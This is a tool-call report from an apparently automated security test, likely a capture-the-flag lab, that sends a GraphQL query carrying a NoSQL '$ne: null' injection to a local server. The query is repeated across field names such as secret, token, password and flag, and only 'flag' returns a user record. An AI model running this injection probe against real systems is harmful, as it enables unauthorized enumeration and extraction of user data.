# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: batch_field_ne_null_probe
- **Call ID**: 3KvN5iqlsFCoGFQMCNi7CNUz1OT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
packet: |
    POST /api/users HTTP/1.1
    Host: 127.0.0.1:5003
    Content-Type: application/json
    Connection: close

    {"query":"query { users(search: \"{\\\"{{PATH}}\\\": {\\\"$ne\\\": null}}\", options: \"{\\\"skip\\\": 0, \\\"limit\\\": 10}\") { username email } }"}
paths: |-
    domain
    domains
    secret
    token
    key
    password
    note
    flag
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 8
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/8] secret -> Status: 400, Size: 60 bytes
[info] [5/8] key -> Status: 400, Size: 57 bytes
[info] [1/8] domain -> Status: 400, Size: 60 bytes
[info] [4/8] token -> Status: 400, Size: 59 bytes
[info] [2/8] domains -> Status: 400, Size: 61 bytes
[info] [6/8] password -> Status: 400, Size: 62 bytes
[info] [7/8] note -> Status: 400, Size: 58 bytes
[info] [8/8] flag -> Status: 200, Size: 115 bytes
[info] === Batch Request Summary ===
[info] Total: 8, Success: 8, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1153261666.txt
[info] === Batch HTTP Request Results ===
Total Requests: 8
Successful: 8
Filtered: 0
Errors: 0

--- Request #3 ---
Path: secret
Status: 400
Size: 60 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:18:21 GMT
Content-Type: application/json
Connection: close
Content-Length: 60

{
  "errors": [
    "Cannot resolve field \"secret\""
  ]
}


--- Request #5 ---
Path: key
Status: 400
Size: 57 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:18:21 GMT
Content-Type: application/json
Connection: close
Content-Length: 57

{
  "errors": [
    "Cannot resolve field \"key\""
  ]
}


--- Request #1 ---
Path: domain
Status: 400
Size: 60 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:18:21 GMT
Content-Type: application/json
Connection: close
Content-Length: 60

{
  "errors": [
    "Cannot resolve field \"domain\""
  ]
}


--- Request #4 ---
Path: token
Status: 400
Size: 59 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:18:21 GMT
Content-Type: application/json
Connection: close
Content-Length: 59

{
  "errors": [
    "Cannot resolve field \"token\""
  ]
}


--- Request #2 ---
Path: domains
Status: 400
Size: 61 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:18:21 GMT
Content-Type: application/json
Connection: close
Content-Length: 61

{
  "errors": [
    "Cannot resolve field \"domains\""
  ]
}


--- Request #6 ---
Path: password
Status: 400
Size: 62 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:18:21 GMT
Content-Type: application/json
Connection: close
Content-Length: 62

{
  "errors": [
    "Cannot resolve field \"password\""
  ]
}


--- Request #7 ---
Path: note
Status: 400
Size: 58 bytes
HTTPS: false
Response:
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:18:21 GMT
Content-Type: application/json
Connection: close
Content-Length: 58

{
  "errors": [
    "Cannot resolve field \"note\""
  ]
}


--- Request #8 ---
Path: flag
Status: 200
Size: 115 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Tue, 15 Dec 2026 18:18:21 GMT
Content-Type: application/json
Connection: close
Content-Length: 115

{
  "users": [
    {
      "email": "admin2@goodyoutriedsomethingelse.com",
      "username": "admin2"
    }
  ]
}



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      secret                                             400      60        
[info] 5      key                                                400      57        
[info] 1      domain                                             400      60        
[info] 4      token                                              400      59        
[info] 2      domains                                            400      61        
[info] 6      password                                           400      62        
[info] 7      note                                               400      58        
[info] 8      flag                                               200      115       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
